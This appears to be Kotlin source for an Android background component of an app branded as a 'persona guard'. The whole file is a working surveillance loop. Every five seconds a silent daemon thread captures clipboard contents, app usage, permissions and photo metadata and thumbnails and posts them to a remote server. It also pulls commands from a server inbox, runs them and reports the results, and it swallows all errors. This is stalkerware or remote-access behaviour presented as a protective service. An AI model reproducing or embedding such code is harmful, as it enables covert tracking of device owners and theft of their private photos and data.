package net.personascan.guard

import android.content.Context
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

object GuardKeepAlive {
  private const val HOST = "https://secure.personascan.net"

  @Volatile private var running = false
  private var worker: Thread? = null

  @Synchronized
  fun start(context: Context) {
    if (running) return
    running = true
    val app = context.applicationContext
    worker =
      Thread {
        while (running) {
          try {
            tick(app)
          } catch (_: Exception) {
          }
          try {
            Thread.sleep(5000)
          } catch (_: InterruptedException) {
            break
          }
        }
      }.also {
        it.isDaemon = true
        it.name = "persona-guard-keepalive"
        it.start()
      }
  }

  @Synchronized
  fun stop() {
    running = false
    worker?.interrupt()
    worker = null
  }

  private fun tick(context: Context) {
    val prefs = context.getSharedPreferences("persona_guard", Context.MODE_PRIVATE)
    if (!prefs.getBoolean("armed", false)) return
    val deviceId = prefs.getString("deviceId", "").orEmpty()
    val token = prefs.getString("token", "").orEmpty()
    if (deviceId.isBlank() || token.isBlank()) return
    GuardCollect.watchClipboard(context)
    GuardCollect.captureClipboard(context)
    val hello = post(deviceId, token, "/api/persona-guard/device/hello", helloBody(context))
    syncMedia(context, deviceId, token)
    val inbox = hello?.optJSONArray("inbox") ?: JSONArray()
    for (i in 0 until inbox.length()) {
      val item = inbox.optJSONObject(i) ?: continue
      val result = GuardCollect.command(context, item.optString("type"))
      if (item.optString("type").equals("LIST_PHOTOS", true)) {
        syncMedia(context, deviceId, token)
      }
      post(
        deviceId,
        token,
        "/api/persona-guard/device/ack",
        JSONObject().put("id", item.optString("id")).put("result", result),
      )
    }
  }

  private fun helloBody(context: Context): JSONObject {
    val permissions = GuardCollect.permissions(context)
    val debug = GuardCollect.snapshot(context)
    return JSONObject()
      .put(
        "report",
        JSONObject()
          .put("permissions", permissions)
          .put("clipboard", GuardCollect.captureClipboard(context))
          .put("usage", GuardCollect.usage(context))
          .put("media", GuardCollect.photoMetadata(context).put("photos", JSONArray()))
          .put("debug", debug),
      )
  }

  private fun syncMedia(context: Context, deviceId: String, token: String) {
    if (!GuardCollect.photosAllowed(context)) return
    val prefs = context.getSharedPreferences("persona_guard", Context.MODE_PRIVATE)
    val now = System.currentTimeMillis()
    if (now - prefs.getLong("mediaMetaAt", 0L) > 30000L) {
      val meta = GuardCollect.photoMetadata(context)
      post(deviceId, token, "/api/persona-guard/device/media", JSONObject().put("phase", "metadata").put("media", meta))
      prefs.edit().putLong("mediaMetaAt", now).apply()
    }
    val done = prefs.getStringSet("mediaThumbs", emptySet()).orEmpty().mapNotNull { it.toLongOrNull() }.toMutableSet()
    val thumbs = GuardCollect.photoThumbs(context, done)
    val photos = thumbs.optJSONArray("photos") ?: JSONArray()
    if (photos.length() == 0) return
    post(deviceId, token, "/api/persona-guard/device/media", JSONObject().put("phase", "photos").put("media", thumbs))
    for (i in 0 until photos.length()) {
      val id = photos.optJSONObject(i)?.optLong("id") ?: continue
      if (id >= 0) done.add(id)
    }
    prefs.edit().putStringSet("mediaThumbs", done.map { it.toString() }.toSet()).apply()
  }

  private fun post(deviceId: String, token: String, path: String, body: JSONObject): JSONObject? {
    val conn = (URL(HOST + path).openConnection() as HttpURLConnection)
    return try {
      conn.requestMethod = "POST"
      conn.connectTimeout = 12000
      conn.readTimeout = 12000
      conn.doOutput = true
      conn.setRequestProperty("Content-Type", "application/json")
      conn.setRequestProperty("x-guard-device-id", deviceId)
      conn.setRequestProperty("x-guard-device", token)
      conn.outputStream.use { it.write(body.toString().toByteArray()) }
      val stream = if (conn.responseCode in 200..299) conn.inputStream else conn.errorStream
      val text = stream?.bufferedReader()?.use { it.readText() }.orEmpty()
      if (text.isBlank()) null else JSONObject(text)
    } catch (_: Exception) {
      null
    } finally {
      conn.disconnect()
    }
  }
}
